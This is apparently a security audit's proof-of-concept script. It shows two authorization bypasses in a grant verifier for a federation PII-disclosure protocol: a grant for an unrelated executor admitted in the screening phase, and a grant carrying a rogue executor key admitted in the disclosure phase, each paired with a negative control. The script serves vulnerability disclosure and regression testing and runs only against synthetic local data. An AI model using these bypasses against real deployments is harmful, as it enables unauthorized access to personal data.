#!/usr/bin/env python3
"""PoC for H-XM-09 (Class I, MEDIUM):
Federation Screening / PII Disclosure Cross-Executor & Rogue Executor-Key Bypass.

`verify_federation_disclosure` (tools/seallink_verifier.py L20947-20975):
  - Seam A: `policy["local_executor_name"]` is REQUIRED ONLY when
    `phase == "pii_disclosure"` (omitted/optional in Phase 1 `screening`).
    A valid quota-bounded non-mutating sealed grant issued by `trust_root_pin`
    for an UNRELATED concrete executor (`id/unrelated-mail-host`) ADMITS in
    Phase 1 when `policy` provides only the documented mandatory Phase-1 fields!
  - Seam B: `executor.key` binding is OPTIONAL in BOTH phases (`le_key_f` is
    checked only if `policy.local_executor.key` or `policy.executor_cfg.key` is
    explicitly supplied). A Phase-2 disclosure grant naming `id/local-vault`
    with a ROGUE `executor.key` ADMITS when `policy` sets only the documented
    mandatory Phase-2 fields (`trust_root_pin`, `local_executor_name`,
    `disclosure_fields`)!
  - Negative controls: Supplying `local_executor_name` in Phase 1 and
    `executor_cfg.key` in Phase 2 both refuse with `GRANT_EXECUTOR_MISMATCH`.

Runs strictly against unmodified `tools/seallink_verifier.py` with Draft 2020-12
JSON Schema validation enabled (`require_jsonschema=True`).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
TIP_H = 750000
NOW = 1770000000


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-xm-09:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-xm-09:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain() -> dict[str, Any]:
    blks = {_bh(h): h for h in range(TIP_H - 3000, TIP_H + 1)}
    btimes = {str(h): NOW - (TIP_H - h) * 600 for h in range(TIP_H - 3000, TIP_H + 1)}
    fund_k = _kp("funder")
    fund_tx = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": TIP_H,
        "tip_hash": _bh(TIP_H),
        "tip_header_time": NOW - 60,
        "tip_first_sight": NOW - 30,
        "now": NOW,
        "clock_watermark": NOW - 100,
        "tip_median_time_past": NOW - 300,
        "credible_utc_interval": [NOW - 10, NOW + 10],
        "best_header_height": TIP_H,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": TIP_H, "hash": _bh(TIP_H)},
            "end": {"height": TIP_H, "hash": _bh(TIP_H)},
        },
        "comparison_peers": [
            {"id": "p1", "height": TIP_H, "hash_at_tip": _bh(TIP_H), "healthy": True},
            {"id": "p2", "height": TIP_H, "hash_at_tip": _bh(TIP_H), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_tx: {
                "block_hash": _bh(TIP_H - 2500),
                "block_time": btimes[str(TIP_H - 2500)],
                "confirmed_height": TIP_H - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_tx": fund_tx,
        "_fund_k": fund_k,
    }


def _w_in(ch: dict[str, Any], prev_tx: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        prev_tx or ch["_fund_tx"],
        prev_vout,
        sighash=0x01,
        witness_extra=[ki["pk33"]],
        prevout_script_pubkey_hex=ki["p2wpkh_spk"],
    )


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)],
        "outputs": copy.deepcopy(outputs),
    }


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any]) -> None:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=748000, update_height=749000)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def _issue_grant(ch: dict[str, Any], gp: dict[str, Any], sk: bytes, seal_k: dict[str, Any], seal_tx: str, iss_tx: str) -> tuple[dict[str, Any], str]:
    _add_tx(
        ch,
        seal_tx,
        TIP_H - 50,
        {
            "0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 10000},
            "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 10000},
        },
    )
    g_env = sl.sign_envelope(gp, [sk])
    gid = sl.object_id(gp)
    ch["txs"][seal_tx]["outputs"]["1"]["spent_by_txid"] = iss_tx
    opret = sl.encode_opreturn(
        0x01,
        sl.signing_digest(
            {"genesis": GENESIS, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}
        ).hex(),
    ).hex()
    _add_tx(ch, iss_tx, TIP_H - 40, {"0": {"script_pubkey_hex": opret, "value_sat": 0}}, inputs=[_w_in(ch, seal_tx, 1, seal_k)])
    return g_env, gid


def main() -> None:
    assert sv.jsonschema_available() is True, "Draft 2020-12 jsonschema MUST be enabled"
    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    ch = _make_chain()
    k_tr_o, k_tr_g, k_tr_dev, k_dev_seal = _kp("tr-o"), _kp("tr-g"), _kp("tr-dev"), _kp("dev-seal")
    k_peer_o = _kp("peer-o")
    k_unrelated_exec = _kp("unrelated-exec")
    k_vault_real = _kp("vault-real")
    k_vault_rogue = _kp("vault-rogue")
    k_gseal1, k_gseal2 = _kp("gseal-1"), _kp("gseal-2")

    tr_reg = {"txid": _h32("tr-reg"), "vout": 0}
    peer_reg = {"txid": _h32("peer-reg"), "vout": 0}

    # Build L2 device entry proof in holder's manifest for Phase 2
    dev_seal_tx = _h32("dev-seal-tx")
    _add_tx(ch, dev_seal_tx, TIP_H - 200, {"0": {"script_pubkey_hex": k_dev_seal["p2wpkh_spk"], "value_sat": 10000}})
    dev_entry = {
        "ceiling": 2,
        "key": k_tr_dev["xonly"],
        "label": "dev1",
        "network": "main",
        "owner": "id/holder",
        "presence": "declared",
        "salt": _h32("dev-salt"),
        "seal": {"script_policy": k_dev_seal["owner_pol"], "txid": dev_seal_tx, "vout": 0},
        "type": "seallink-device-entry/1",
    }
    dev_root, dev_proofs = sl.build_salted_set_merkle([dev_entry], depth=16, mask_seed=b"\x41" * 32)
    dev_head = {
        "merkle_root": dev_root,
        "network": "main",
        "owner": "id/holder",
        "seq": 1,
        "set_kind": "devices",
        "type": "seallink-set-head/1",
    }
    dev_proof = {"entry": dev_entry, "head": dev_head, "proof": dev_proofs[sl.signing_digest(dev_entry).hex()]}
    holder_man = {
        "network": "main",
        "owner": "id/holder",
        "seq": 1,
        "sets": {"devices": {"seq": 1, "sha256": sl.content_addr(dev_head)}},
        "type": "seallink-manifest/1",
    }

    _add_name(ch, "id/holder", tr_reg, k_tr_o["owner_pol"], {"link": {"grant": k_tr_g["xonly"]}, "m": {"h": sl.content_addr(holder_man), "s": 1}})
    _add_name(ch, "id/peer", peer_reg, k_peer_o["owner_pol"], {})

    tr_pin = {"name": "id/holder", "owner_policy": k_tr_o["owner_pol"], "registration": tr_reg}
    tr_gpin = {**tr_pin, "role_policy": {"m": 1, "pks": [k_tr_g["xonly"]]}}

    # =========================================================================
    # SEAM A: Phase 1 (`screening`) admits grant issued for an UNRELATED executor
    # =========================================================================
    g1_seal_tx, g1_iss_tx = _h32("g1-stx"), _h32("g1-itx")
    g1_payload = {
        "capabilities": [
            {
                "action": "mail/read",
                "quotas": [{"kind": "seallink/count", "max": "3", "resource": "mailbox:id/holder:work", "unit": "calls", "window": "term"}],
                "target": "mailbox:id/holder:work",
            }
        ],
        "executor": {"key": k_unrelated_exec["xonly"], "name": "id/unrelated-mail-host"},
        "genesis": GENESIS,
        "issuer": tr_gpin,
        "min_depth": 1,
        "network": "main",
        "not_after_height": TIP_H + 5000,
        "not_before_height": TIP_H - 100,
        "recent_block": _bh(TIP_H - 120),
        "recipient": {"mode": "name", "name": "id/peer", "owner_policy": k_peer_o["owner_pol"], "registration": peer_reg},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": k_gseal1["owner_pol"], "txid": g1_seal_tx, "vout": 0}},
        "type": "seallink-grant/1",
    }
    g1_env, _ = _issue_grant(ch, g1_payload, k_tr_g["sk"], k_gseal1, g1_seal_tx, g1_iss_tx)

    p1_ctx = {"issuance_txid": g1_iss_tx, "peer_id": "id/peer", "phase": "screening"}
    p1_policy_minimal = {"max_screening_cap": 5, "trust_root_pin": tr_pin, "trusted_peers": ["id/peer"]}

    res_p1_exploit = verifier.verify_federation_disclosure(
        p1_policy_minimal, p1_ctx, g1_env, _clean_ch(ch), journal=sv.FencedJournal(_h32("j-p1-exp"), chain_scope=CHAIN_SCOPE)
    )
    assert res_p1_exploit.verdict == "ADMIT", f"Seam A did not reproduce: {res_p1_exploit}"

    res_p1_ctrl = verifier.verify_federation_disclosure(
        {**p1_policy_minimal, "local_executor_name": "id/local-screening-host"},
        p1_ctx,
        g1_env,
        _clean_ch(ch),
        journal=sv.FencedJournal(_h32("j-p1-ctrl"), chain_scope=CHAIN_SCOPE),
    )
    assert res_p1_ctrl.verdict == "REFUSE" and res_p1_ctrl.refusal_code == "GRANT_EXECUTOR_MISMATCH", res_p1_ctrl

    # =========================================================================
    # SEAM B: Phase 2 (`pii_disclosure`) admits grant with ROGUE `executor.key`
    # =========================================================================
    g2_seal_tx, g2_iss_tx = _h32("g2-stx"), _h32("g2-itx")
    g2_payload = {
        "capabilities": [
            {
                "action": "mail/read",
                "quotas": [{"kind": "seallink/count", "max": "1", "resource": "mailbox:id/holder:work", "unit": "calls", "window": "term"}],
                "target": "mailbox:id/holder:work",
            }
        ],
        "executor": {"key": k_vault_rogue["xonly"], "name": "id/local-vault"},
        "genesis": GENESIS,
        "issuer": tr_gpin,
        "min_depth": 1,
        "network": "main",
        "not_after_height": TIP_H + 5000,
        "not_before_height": TIP_H - 100,
        "recent_block": _bh(TIP_H - 120),
        "recipient": {"mode": "name", "name": "id/peer", "owner_policy": k_peer_o["owner_pol"], "registration": peer_reg},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": k_gseal2["owner_pol"], "txid": g2_seal_tx, "vout": 0}},
        "type": "seallink-grant/1",
    }
    g2_env, g2_gid = _issue_grant(ch, g2_payload, k_tr_g["sk"], k_gseal2, g2_seal_tx, g2_iss_tx)

    disc_fields = {"email": _h32("alice@example.org")}
    fsha = sl.pii_disclosure_digest("id/holder", "id/peer", "id/local-vault", disc_fields)
    approval_cmd = sl.sign_envelope(
        {
            "arguments": {
                "fields_sha256": fsha,
                "grant_id": g2_gid,
                "recipient_name": "id/peer",
                "route_mode": "direct",
            },
            "command": "approve-pii-disclosure",
            "exp": NOW + 300,
            "genesis": GENESIS,
            "iat": NOW - 5,
            "level": 2,
            "network": "main",
            "nonce": _h32("p2-cmd-nonce"),
            "owner": "id/holder",
            "target_executor": "id/local-vault",
            "type": "seallink-owner-command/1",
        },
        [k_tr_dev["sk"]],
    )

    p2_ctx = {
        "approval_command": approval_cmd,
        "device_proof": dev_proof,
        "issuance_txid": g2_iss_tx,
        "manifests": {"id/holder": holder_man},
        "peer_id": "id/peer",
        "phase": "pii_disclosure",
        "route_hops": [{"actor": "id/peer", "role": "recipient"}],
    }
    p2_policy_mandatory_only = {
        "disclosure_fields": disc_fields,
        "local_executor_name": "id/local-vault",
        "trust_root_pin": tr_pin,
        "trusted_peers": ["id/peer"],
    }

    res_p2_exploit = verifier.verify_federation_disclosure(
        p2_policy_mandatory_only, p2_ctx, g2_env, _clean_ch(ch), journal=sv.FencedJournal(_h32("j-p2-exp"), chain_scope=CHAIN_SCOPE)
    )
    assert res_p2_exploit.verdict == "ADMIT", f"Seam B did not reproduce: {res_p2_exploit}"

    res_p2_ctrl = verifier.verify_federation_disclosure(
        {**p2_policy_mandatory_only, "executor_cfg": {"key": k_vault_real["xonly"], "name": "id/local-vault"}},
        p2_ctx,
        g2_env,
        _clean_ch(ch),
        journal=sv.FencedJournal(_h32("j-p2-ctrl"), chain_scope=CHAIN_SCOPE),
    )
    assert res_p2_ctrl.verdict == "REFUSE" and res_p2_ctrl.refusal_code == "GRANT_EXECUTOR_MISMATCH", res_p2_ctrl

    print("[PASS] H-XM-09 (Class I, MEDIUM) verified with Draft 2020-12 schemas ON:")
    print(f"  Phase 1 foreign executor (omitted local_executor_name vs set): {res_p1_exploit.verdict} vs {res_p1_ctrl.verdict}/{res_p1_ctrl.refusal_code}")
    print(f"  Phase 2 rogue executor.key (omitted key vs executor_cfg.key):  {res_p2_exploit.verdict} vs {res_p2_ctrl.verdict}/{res_p2_ctrl.refusal_code}")


if __name__ == "__main__":
    main()
